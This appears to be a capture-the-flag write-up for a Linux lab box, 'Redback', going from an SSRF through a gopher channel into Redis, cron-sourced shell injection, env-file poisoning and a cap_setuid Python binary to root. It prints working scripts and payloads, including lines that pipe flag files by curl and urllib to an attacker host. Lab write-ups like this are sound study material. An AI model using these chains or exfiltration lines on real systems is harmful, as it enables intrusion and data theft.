![cover](images/redback/cover.jpg)

## Overview

<strong>Difficulty:</strong> Hard | <strong>OS:</strong> Linux | <strong>Points:</strong> 80

Redback is a Linux boot2root with one external port: 80. Behind it sits nginx, Rails 7.1.6 in development, Camaleon CMS, sqlite3 and Redis. A planted preview plugin has an SSRF whose scheme allowlist is checked only on the first URL. A redirector turns it into a blind gopher channel into Redis. The slowlog shows a cron poller that sources a Redis value as shell, giving www-data. The account is in devops, which can write the env file a deploy cron sources. That gives deploy and the user flag. A deploy-only Python binary with cap_setuid=ep gives root.

## Recon

```bash
# Nmap 7.98 scan initiated Mon Dec 14 00:16:32 2026 as: nmap -Pn -p- --min-rate 2000 -T4 -oN nmap_full.txt 10.10.102.138
Warning: 10.10.102.138 giving up on port because retransmission cap hit (6).
Nmap scan report for 10.10.102.138
Host is up (0.19s latency).
Not shown: 64608 closed tcp ports (conn-refused), 926 filtered tcp ports (no-response)
PORT   STATE SERVICE
80/tcp open  http

# Nmap done at Mon Dec 14 00:17:40 2026 -- 1 IP address (1 host up) scanned in 68.44 seconds
```

The Rails properties page is open in development mode and hands over the stack in one request:

```bash
$ curl -s http://10.10.102.138/ | grep -o "<title>[^<]*"
<title>Redback Security Group</title>
$ curl -s http://10.10.102.138/rails/info/properties | grep -iE "rails|environment|adapter"
Rails 7.1.6, development, sqlite3, app root /opt/redback/cms
```

![port 80, the Rails properties page and the SSRF echo](images/redback/t1_recon.png)

Rails 7.1.6 in development, sqlite3, app root at /opt/redback/cms.

## The preview SSRF

Camaleon has a preview action that fetches a URL for the editor. Here it is a planted plugin. The scheme allowlist is checked on the initial URL only, and followlocation never re-validates after a redirect. An initializer sets redir_protocols = 0x3FFFFFF, which enables gopher on purpose. We prove the fetch with a listener:

```bash
$ curl -s "http://10.10.102.138/ajax?action_name=preview&url=http://10.10.0.186:8891/"
<div class='preview-card'><pre>RB-OK</pre></div>
```

![the preview card echoing RB-OK from our server](images/redback/ssrf_preview.png)

Our server answered RB-OK and the box fetched it. Next, a 302 redirector. It decodes a base64 gopher URL into Location, so the follow-up from Rails lands on gopher://127.0.0.1:6379:

```bash
#!/usr/bin/env python3
# redir.py - 302 any base64 target
import http.server, base64
from urllib.parse import urlparse, parse_qs
class H(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        q = parse_qs(urlparse(self.path).query)
        if "u" in q:
            target = base64.urlsafe_b64decode(q["u"][0] + "===").decode()
            self.send_response(302)
            self.send_header("Location", target)
            self.end_headers()
        else:
            self.send_response(200); self.send_header("Content-Type", "text/plain")
            self.end_headers(); self.wfile.write(b"RB-OK\n")
    def log_message(self, *a): pass
http.server.ThreadingHTTPServer(("0.0.0.0", 8891), H).serve_forever()
```

<strong>Download:</strong> [exfil.py](https://raw.githubusercontent.com/1nt1m4cy/CTFs/main/Nestcon/poc/redback/exfil.py)

<strong>Download:</strong> [redir.py](https://raw.githubusercontent.com/1nt1m4cy/CTFs/main/Nestcon/poc/redback/redir.py)

## The internal health endpoint

A loopback health endpoint on port 3000 is reachable through the SSRF, and it leaks the Redis URL with the password inline:

```bash
$ curl -s "http://10.10.102.138/ajax?action_name=preview&url=http://127.0.0.1:3000/internal/health"
{"status":"ok","services":{"redis":{"url":"redis://:R3dis_Int3rnal_c4che@127.0.0.1:6379/0"}}}
```

![the internal health endpoint leaking the Redis password](images/redback/health_json.png)

Redis is loopback only, password R3dis_Int3rnal_c4che. Gopher gets us there.

## The gopher channel

Gopher sends our bytes to the target port and nothing comes back through the preview, so this is blind. The fire helper builds an inline RESP payload, wraps it in a gopher URL and points the preview at our redirector:

```bash
#!/usr/bin/env python3
# gopher.py - inline RESP through the SSRF
import base64, urllib.parse, subprocess, time
TARGET = "10.10.102.138"
REDIS_PW = "R3dis_Int3rnal_c4che"
def fire(cmds, show=False):
    payload = ("\r\n".join(cmds) + "\r\nQUIT\r\n").encode()
    g = "gopher://127.0.0.1:6379/_" + urllib.parse.quote_from_bytes(b"\r\n" + payload, safe="")
    u = base64.urlsafe_b64encode(g.encode()).decode().rstrip("=")
    url = f"http://{TARGET}/ajax?action_name=preview&url=" + urllib.parse.quote("http://10.10.0.186:8891/?u=" + u, safe="")
    t = time.time()
    r = subprocess.run(["curl", "-s", "-m", "15", url], capture_output=True, text=True)
    if show:
        print(r.stdout[:300])
    return time.time() - t
# AUTH check via CLIENT PAUSE timing
t = fire(["AUTH " + REDIS_PW, "CLIENT PAUSE 2500"])
print(f"AUTH+PAUSE: {t:.1f}s (>=3s = valid)")
t2 = fire(["AUTH wrongpw", "CLIENT PAUSE 2500"])
print(f"wrong+PAUSE: {t2:.1f}s")
```

<strong>Download:</strong> [gopher.py](https://raw.githubusercontent.com/1nt1m4cy/CTFs/main/Nestcon/poc/redback/gopher.py)

We verify the password by timing. CLIENT PAUSE 2500 only blocks if AUTH succeeded:

```bash
$ python3 gopher.py
AUTH+PAUSE: 3.4s (>=3s = valid)
wrong+PAUSE: 0.8s
```

## The slowlog tap

We have blind execution on Redis. We run `CONFIG SET slowlog-log-slower-than 0` so every command is recorded, then read it back. Reading is the trick. EVAL puts the slowlog into a key, then MIGRATE ships that key to a listener on our side with COPY. No Redis reply travels back through the SSRF:

```bash
local s=redis.call('SLOWLOG','GET',128) local v=cjson.encode(s)
redis.call('SET','rb_tap',v)
return redis.call('MIGRATE','10.10.0.186',9995,'rb_tap',0,5000,'COPY')
```

The listener prints dumps. Within 70s the slowlog repeats one pattern:

```bash
[..,"AUTH","(redacted)"],..
[..,"GET","app:config"],..
```

Something polls app:config every 60s. That something is a cron job.

## The config poller

The job is /opt/redback/scripts/cache_refresh.sh, run by www-data every minute. It reads app:config, writes it to /tmp/.app_config and sources that file as shell:

```bash
* * * * * www-data /opt/redback/scripts/cache_refresh.sh

config=$(redis-cli -a "$REDIS_PASS" GET app:config)
printf '%s\n' "$config" > /tmp/.app_config
. /tmp/.app_config
```

Any shell metacharacter in the Redis value executes as www-data. One gotcha: the inline RESP value must contain no raw double quote, so every larger payload from here is base64 encoded.

## RCE as www-data

Point app:config at a command that writes into the public directory, then wait for the tick:

```bash
$ SET app:config "id > /opt/redback/cms/public/pwn.txt"
$ curl -s http://10.10.102.138/pwn.txt
uid=33(www-data) gid=33(www-data) groups=33(www-data),1001(devops)
```

![the gopher channel, the poller and the www-data RCE](images/redback/t2_rce.png)

We are www-data, and the extra group is devops, the next hop. A cleaner deletes files from foreign uids in webroot and /tmp within seconds, so exfil over HTTP.

## Privesc recon

Dump the files through the poller into a read file in the webroot:

```bash
( id; cat /etc/crontab; ls -la /opt/redback/scripts /opt/redback/config; \
  cat /opt/redback/scripts/health_monitor.sh; getcap /usr/local/bin/python3-priv ) \
  > /opt/redback/cms/public/r.txt 2>&1
```

Three findings. A deploy cron runs every three minutes and sources app.env. app.env is group writable by devops, and we are devops. A Python binary carries setuid capability:

```bash
*/3 * * * * deploy /opt/redback/scripts/health_monitor.sh
*  * * * * www-data /opt/redback/scripts/cache_refresh.sh

health_monitor.sh:
  . /opt/redback/config/app.env
  curl -sf http://127.0.0.1:3000/ > /dev/null 2>&1

app.env:  -rw-rw-r-- 1 deploy devops

/usr/local/bin/python3-priv cap_setuid=ep
```

## User flag: poisoning app.env

The flag receiver is a small HTTP server that logs POST bodies:

```bash
import http.server
class H(http.server.BaseHTTPRequestHandler):
    def do_POST(self):
        n = int(self.headers.get("Content-Length", 0))
        b = self.rfile.read(n)
        print(f"\n=== {self.path} ===\n{b.decode(errors='replace')}", flush=True)
        open("flags.log", "ab").write(b + b"\n")
        self.send_response(200); self.send_header("Content-Length", "2"); self.end_headers()
        self.wfile.write(b"ok")
    def log_message(self, *a): pass
http.server.ThreadingHTTPServer(("0.0.0.0", 8898), H).serve_forever()
```

The deploy cron sources app.env as shell. A substitution in a value runs as deploy. Build the env file, base64 it to avoid quoting problems, and have the poller write it:

```bash
env = ("APP_NAME=redback\nMONITOR_INTERVAL=180\n"
       "LOG_LEVEL=info$(cat /home/deploy/user.txt | "
       "curl -s -X POST --data-binary @- http://10.10.0.186:8898/uf)\n")
b64 = base64.b64encode(env.encode()).decode()
fire(["AUTH R3dis_Int3rnal_c4che",
      'SET app:config "echo ' + b64 + ' | base64 -d > /opt/redback/config/app.env"'])
```

The poller writes the file on its next tick. The deploy cron sources it within three minutes. The exfil listener prints:

```bash
=== POST /uf ===
nestcon{redback_user_7e8f27d33e50}
```

## Root: the cap_setuid Python

python3-priv is deploy owned with cap_setuid=ep. Running it in the same substitution lets us call os.setuid(0) and send the root flag over HTTP:

```bash
py = ('import os,urllib.request;os.setuid(0);'
      'urllib.request.urlopen("http://10.10.0.186:8898/rf",'
      'data=open("/root/root.txt","rb").read())')
env = ("APP_NAME=redback\nMONITOR_INTERVAL=180\n"
       "LOG_LEVEL=info$(/usr/local/bin/python3-priv -c '" + py + "')\n")
b64 = base64.b64encode(env.encode()).decode()
fire(["AUTH R3dis_Int3rnal_c4che",
      'SET app:config "echo ' + b64 + ' | base64 -d > /opt/redback/config/app.env"'])
```

Wait for the tick. The listener prints:

```bash
=== POST /rf ===
nestcon{redback_root_5816a0a7f3ba}
```

![the cap_setuid Python exfiltrating the root flag](images/redback/t3_root.png)

## Attack chain

```bash
Nmap: 80 -> nginx + Rails 7.1.6 dev + Camaleon CMS + Redis
  |
  v
/ajax?action_name=preview -> SSRF (scheme checked on initial URL only)
  |
  v
302 redirect -> gopher://127.0.0.1:6379 -> blind Redis channel
  |
  +--> /internal/health leaks redis://:R3dis_Int3rnal_c4che@...
  |
  v
SLOWLOG tap -> GET app:config every 60s -> cache_refresh.sh sources it
  |
  v
SET app:config -> shell as www-data (groups: www-data, devops)
  |
  v
*/3 deploy health_monitor.sh sources app.env (deploy:devops, 664)
  |
  v
KEY=value$(cat /home/deploy/user.txt | curl ...) -> user flag as deploy
  |
  v
python3-priv cap_setuid=ep -> os.setuid(0) -> root flag
```
